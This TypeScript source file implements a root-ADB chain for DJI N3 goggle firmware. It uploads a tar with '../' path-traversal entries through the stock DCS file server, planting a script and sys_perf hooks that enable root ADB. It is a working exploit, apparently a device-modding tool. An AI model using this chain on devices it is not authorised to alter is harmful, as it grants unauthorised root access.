// N3 firmware 01.00.1000 and later root-ADB provisioning when dji_blackbox 19/31 rejects commands
// (0xd6): the stock DCS file server imports a tar with ../ traversal into /data, /cache, /blackbox as
// dji_services; a stock sys_perf hook then runs the ADB switch script. Ported from OpenDJI's live
// 1000/1300 chain (findings/root-and-security/n3-permaroot-hunt.md, tools/duml). Pure framing/tar
// helpers plus a USB-free DcsLink, so the whole exchange is unit-testable.
// Adapted from OpenDJI's sys_perf_transport.py and DCS scripts (MIT, Copyright (c) 2026 LAP87;
// see THIRD-PARTY-NOTICES).

import { parseDumlFrames, type UsbLike } from "./blackbox.ts";
import type { DcsConfig, SysPerfConfig } from "./contract.ts";
import { frame } from "./duml.ts";
import { sysPerfHookPaths } from "./sysperf.ts";

export interface TarEntry {
  path: string;
  data: Uint8Array;
  mode?: number;
}

const enc = new TextEncoder();

/** Pure JS MD5 (WebCrypto has no MD5; DCS block uploads are keyed by MD5). */
export function md5(data: Uint8Array): Uint8Array {
  const s = [
    7, 12, 17, 22, 7, 12, 17, 22, 7, 12, 17, 22, 7, 12, 17, 22,
    5, 9, 14, 20, 5, 9, 14, 20, 5, 9, 14, 20, 5, 9, 14, 20,
    4, 11, 16, 23, 4, 11, 16, 23, 4, 11, 16, 23, 4, 11, 16, 23,
    6, 10, 15, 21, 6, 10, 15, 21, 6, 10, 15, 21, 6, 10, 15, 21,
  ];
  const K = new Uint32Array(64);
  for (let i = 0; i < 64; i++) K[i] = Math.floor(Math.abs(Math.sin(i + 1)) * 0x100000000) >>> 0;
  const total = data.length;
  const padded = new Uint8Array((((total + 8) >>> 6) + 1) << 6);
  padded.set(data);
  padded[total] = 0x80;
  const bits = BigInt(total) * 8n;
  for (let i = 0; i < 8; i++) padded[padded.length - 8 + i] = Number((bits >> BigInt(8 * i)) & 0xffn);
  let a0 = 0x67452301, b0 = 0xefcdab89, c0 = 0x98badcfe, d0 = 0x10325476;
  const M = new Uint32Array(16);
  for (let off = 0; off < padded.length; off += 64) {
    for (let i = 0; i < 16; i++) M[i] = (padded[off + 4 * i] | (padded[off + 4 * i + 1] << 8) |
      (padded[off + 4 * i + 2] << 16) | (padded[off + 4 * i + 3] << 24)) >>> 0;
    let A = a0, B = b0, C = c0, D = d0;
    for (let i = 0; i < 64; i++) {
      let F: number, g: number;
      if (i < 16) { F = (B & C) | (~B & D); g = i; }
      else if (i < 32) { F = (D & B) | (~D & C); g = (5 * i + 1) & 15; }
      else if (i < 48) { F = B ^ C ^ D; g = (3 * i + 5) & 15; }
      else { F = C ^ (B | ~D); g = (7 * i) & 15; }
      const tmp = D;
      D = C; C = B;
      const sum = (A + F + K[i] + M[g]) >>> 0;
      B = (B + ((sum << s[i]) | (sum >>> (32 - s[i])))) >>> 0;
      A = tmp;
    }
    a0 = (a0 + A) >>> 0; b0 = (b0 + B) >>> 0; c0 = (c0 + C) >>> 0; d0 = (d0 + D) >>> 0;
  }
  const out = new Uint8Array(16);
  for (const [i, v] of [a0, b0, c0, d0].entries())
    for (let k = 0; k < 4; k++) out[4 * i + k] = (v >>> (8 * k)) & 0xff;
  return out;
}

function octal(value: number, width: number): Uint8Array {
  return enc.encode(value.toString(8).padStart(width - 1, "0") + "\0");
}

function ustarHeader(path: string, data: Uint8Array, mode: number): Uint8Array {
  let nameText = path, prefixText = "";
  if (enc.encode(path).length > 100) {
    let split = -1;
    for (let i = path.lastIndexOf("/"); i > 0; i = path.lastIndexOf("/", i - 1)) {
      const prefix = enc.encode(path.slice(0, i));
      const name = enc.encode(path.slice(i + 1));
      if (prefix.length <= 155 && name.length <= 100 && name.length) { split = i; break; }
    }
    if (split < 0) throw new Error(`tar path too long: ${path}`);
    prefixText = path.slice(0, split);
    nameText = path.slice(split + 1);
  }
  const prefix = enc.encode(prefixText);
  const name = enc.encode(nameText);
  const h = new Uint8Array(512);
  h.set(name.subarray(0, 100), 0);
  h.set(octal(mode, 8), 100);
  h.set(octal(0, 8), 108);
  h.set(octal(0, 8), 116);
  h.set(octal(data.length, 12), 124);
  h.set(octal(0, 12), 136);
  h.fill(0x20, 148, 156);
  h[156] = 0x30; // regular file
  h.set(enc.encode("ustar\0"), 257);
  h.set(enc.encode("00"), 263);
  h.set(prefix.subarray(0, 155), 345);
  let sum = 0;
  for (const b of h) sum += b;
  h.set(enc.encode(sum.toString(8).padStart(6, "0") + "\0 "), 148);
  return h;
}

/** A USTAR tar (512-byte aligned, name/prefix split as tarfile.USTAR_FORMAT). */
export function ustarTar(entries: TarEntry[]): Uint8Array {
  const parts: Uint8Array[] = [];
  for (const e of entries) {
    const data = e.data;
    parts.push(ustarHeader(e.path, data, e.mode ?? 0o644));
    if (data.length) {
      const padded = new Uint8Array((data.length + 511) & ~511);
      padded.set(data);
      parts.push(padded);
    }
  }
  parts.push(new Uint8Array(1024));
  const total = parts.reduce((n, p) => n + p.length, 0);
  const out = new Uint8Array(total);
  let at = 0;
  for (const p of parts) { out.set(p, at); at += p.length; }
  return out;
}

/** The `./../../../<abs>` traversal entry path the DCS import extracts relative to /data/export/exist. */
export const traversalPath = (abs: string): string => `./../../..${abs.startsWith("/") ? abs : `/${abs}`}`;

/** The switch script the sys_perf hook runs, matching OpenDJI's live N3 1000/1300 DCS chain,
 *  plus cleanup of the hooks, tar and itself so queued hook runs cannot switch USB twice. */
export const DCS_ADB_SCRIPT = [
  "#!/system/bin/sh",
  "setprop service.adb.root 1",
  // init.e3t.usb.rc already sets service.adb.tcp.port 5555 on init_usb2; do not add a TCP listener
  // setup of our own here.
  "setprop sys.usb.config none",
  "sleep 1",
  "setprop sys.usb.config rndis,mass_storage,bulk,acm,adb",
];

export function dcsAdbScript(cfg: DcsConfig, tarName: string, hookPattern = "tg-adb-dcs.sh"): string {
  // Retire every executable artifact before touching USB: a queued or repeated hook then has
  // nothing left to run, and a failed switch does not leave hooks or the tar behind.
  return [
    "#!/system/bin/sh",
    `rm -f /blackbox/system/sys_perf/*/*${hookPattern}*`,
    `rm -f ${cfg.export_dir}/${tarName} ${cfg.exist_dir}/${tarName}`,
    `rm -f ${cfg.adb_script}`,
    ...DCS_ADB_SCRIPT.slice(1),
  ].join("\n") + "\n";
}

/** The tar that enables ADB from stock N3 01.00.1000+: the switch script and the sys_perf hooks. */
export function dcsAdbTar(cfg: DcsConfig, sysPerf: SysPerfConfig, tarName: string): Uint8Array {
  const script = dcsAdbScript(cfg, tarName);
  const hookCommand = `sh ${cfg.adb_script}`;
  const entries: TarEntry[] = [
    { path: traversalPath(cfg.adb_script), data: enc.encode(script), mode: 0o755 },
    ...sysPerfHookPaths(sysPerf, hookCommand).map((p) => ({ path: traversalPath(p), data: new Uint8Array(), mode: 0o644 })),
  ];
  return ustarTar(entries);
}

export interface DcsLink {
  /** Send one DUML frame and collect raw bytes until `done` or timeout. */
  exchange(frame: Uint8Array, timeoutMs: number, done: (blob: Uint8Array) => boolean): Promise<Uint8Array>;
}

function concat(parts: Uint8Array[]): Uint8Array {
  const out = new Uint8Array(parts.reduce((n, p) => n + p.length, 0));
  let at = 0;
  for (const p of parts) { out.set(p, at); at += p.length; }
  return out;
}

/** A DcsLink over USB bulk endpoints of the DUML interface (same pending-read pattern as blackbox). */
export function makeUsbDcsLink(dev: UsbLike, epOut: number, epIn: number, readMs = 100): DcsLink {
  const sleep = (ms: number) => new Promise<void>((r) => setTimeout(r, ms));
  const TIMER = Symbol("timer"), FAILED = Symbol("failed");
  let pending: Promise<{ data?: { buffer: ArrayBufferLike; byteOffset: number; byteLength: number } | null } | null | typeof FAILED> | null = null;
  return {
    async exchange(f, timeoutMs, done) {
      const deadline = Date.now() + timeoutMs;
      let timer: ReturnType<typeof setTimeout> | undefined;
      const late = new Promise<never>((_, reject) => {
        timer = setTimeout(() => reject(new Error("the goggles do not take data over USB; turn them off and on, then try again")), timeoutMs);
      });
      try { await Promise.race([dev.transferOut(epOut, f), late]); } finally { clearTimeout(timer); }
      const chunks: Uint8Array[] = [];
      while (Date.now() < deadline) {
        if (!pending) pending = dev.transferIn(epIn, 1024).catch(() => FAILED);
        const wait = Math.min(readMs, Math.max(1, deadline - Date.now()));
        const r = await Promise.race([pending, sleep(wait).then(() => TIMER)]);
        if (r === TIMER) continue;
        pending = null;
        if (typeof r === "symbol") break;
        if (r?.data?.byteLength) {
          chunks.push(new Uint8Array(r.data.buffer.slice(r.data.byteOffset, r.data.byteOffset + r.data.byteLength)));
          const blob = concat(chunks);
          if (done(blob)) return blob;
        }
      }
      return concat(chunks);
    },
  };
}

const DCS_PREFIX = "msg_send host_id=0x1704 cmd_set=0x0 cmd_id=0x2a data=0x";

/** duss_event_shell 00/89 frame carrying one msg_send command. */
export function dcsShellFrame(cmd: string, seq: number): Uint8Array {
  const b = enc.encode(cmd);
  if (b.length + 1 > 0x3f0) throw new Error(`msg_send command too long (${b.length + 1} > 1008)`);
  return frame([0x2a, 0x8e, seq & 0xff, (seq >> 8) & 0xff, 0x40, 0x00, 0x89, ...b, 0]);
}

export class DcsSession {
  private seq = 0x1800;
  private link: DcsLink;
  constructor(link: DcsLink) { this.link = link; }

  private async shell(cmd: string, timeoutMs: number): Promise<Uint8Array> {
    const seq = this.seq;
    this.seq = (this.seq + 1) & 0xffff;
    const blob = await this.link.exchange(dcsShellFrame(cmd, seq), timeoutMs, (raw) =>
      parseDumlFrames(raw).some((f) => f.sender === 0x8e && f.receiver === 0x2a && f.cmdSet === 0 && f.cmdId === 0x8a &&
        new TextDecoder("latin1").decode(f.payload).includes("msg_send end")));
    const frames = parseDumlFrames(blob).filter((f) => f.sender === 0x8e && f.receiver === 0x2a && f.cmdSet === 0 && f.cmdId === 0x8a);
    if (!frames.length) throw new Error("DCS shell: no reply");
    const text = frames.map((f) => new TextDecoder("latin1").decode(f.payload)).join("");
    if (!text.includes("msg_send end")) throw new Error(`DCS shell: incomplete reply (no msg_send end): ${text.slice(-300)}`);
    if (text.includes("msg send error") || text.includes("failed count: 1/1"))
      throw new Error(`DCS shell: msg_send failed: ${text.slice(-300)}`);
    const matches = [...text.matchAll(/resp_data:\r?\n([0-9a-f ]*)\r?\n/gi)];
    if (!matches.length) throw new Error(`DCS shell: no resp_data: ${text.slice(-300)}`);
    const hex = matches.at(-1)![1].replace(/[ \r\n]/g, "");
    const out = new Uint8Array(hex.length / 2);
    for (let i = 0; i < out.length; i++) out[i] = Number.parseInt(hex.slice(2 * i, 2 * i + 2), 16);
    return out;
  }

  async request(cmdSet: number, cmdId: number, payload: Uint8Array, timeoutMs = 10_000): Promise<Uint8Array> {
    const hex = [...payload].map((b) => b.toString(16).padStart(2, "0")).join("");
    const cmd = cmdSet === 0 && cmdId === 0x2a
      ? `${DCS_PREFIX}${hex}`
      : `msg_send host_id=0x1704 cmd_set=0x${cmdSet.toString(16)} cmd_id=0x${cmdId.toString(16)} data=0x${hex}`;
    return this.shell(cmd, timeoutMs);
  }

  /** Upload a 512-aligned tar and import it; `import_exist` returns 07 08 on success. */
  async uploadAndImport(exportDir: string, name: string, data: Uint8Array, onBlock?: (done: number, total: number) => void): Promise<void> {
    if (data.length % 512) throw new Error("DCS tar length must be a multiple of 512");
    const nameBytes = enc.encode(name);
    const blocks = data.length / 512;
    for (let bi = 0; bi < data.length; bi += 512) {
      const num = bi / 512, blk = data.subarray(bi, bi + 512), total = bi + 512;
      const p1 = new Uint8Array(1 + 4 + 1 + nameBytes.length + 1 + 5);
      let at = 0;
      p1[at++] = 1;
      p1[at++] = total & 0xff; p1[at++] = (total >>> 8) & 0xff; p1[at++] = (total >>> 16) & 0xff; p1[at++] = (total >>> 24) & 0xff;
      p1[at++] = nameBytes.length + 1;
      p1.set(nameBytes, at); at += nameBytes.length;
      p1[at++] = 0; // NUL-terminated name
      p1.set([0, 3, 0, 0, 2], at);
      const r1 = await this.request(0, 0x2a, p1);
      if (r1[0] !== 0) throw new Error(`DCS upload block ${num}: op1 failed (${r1[0]})`);
      if (r1.length >= 14) {
        const exist = (r1[10] | (r1[11] << 8) | (r1[12] << 16) | (r1[13] << 24)) >>> 0;
        if (exist !== bi) throw new Error(`DCS upload block ${num}: expected offset ${bi}, got ${exist}`);
      }
      const p2 = new Uint8Array(5 + 471);
      p2[0] = 2;
      p2.set(blk.subarray(0, 471), 5);
      const r2 = await this.request(0, 0x2a, p2);
      if (r2[0] !== 0) throw new Error(`DCS upload block ${num}: op2 failed (${r2[0]})`);
      const p3 = new Uint8Array(1 + 16);
      p3[0] = 3;
      p3.set(md5(blk), 1);
      const r3 = await this.request(0, 0x2a, p3);
      if (r3.length !== 1 || r3[0] !== 0) throw new Error(`DCS upload block ${num}: op3 failed (${r3[0] ?? "empty"})`);
      onBlock?.(num + 1, blocks);
    }
    const src = enc.encode(`${exportDir}/${name}`);
    const p2 = new Uint8Array(1 + 2 + src.length + 1);
    p2[0] = 2; p2[1] = src.length & 0xff; p2[2] = (src.length >>> 8) & 0xff; p2.set(src, 3);
    const imp = await this.request(0x50, 0x10, p2);
    if (imp.length !== 2 || imp[0] !== 0 || imp[1] !== 2)
      throw new Error(`DCS import_file failed (${[...imp].map((b) => b.toString(16).padStart(2, "0")).join(" ")} )`);
    const fn = enc.encode(name);
    const p8 = new Uint8Array(1 + 2 + fn.length + 1);
    p8[0] = 8; p8[1] = fn.length & 0xff; p8[2] = (fn.length >>> 8) & 0xff; p8.set(fn, 3);
    const done = await this.request(0x50, 0x10, p8, 30_000);
    if (done.length < 2 || done[0] !== 0x07 || done[1] !== 0x08)
      throw new Error(`DCS import_exist failed (${[...done].map((b) => b.toString(16).padStart(2, "0")).join(" ") || "empty"})`);
  }
}
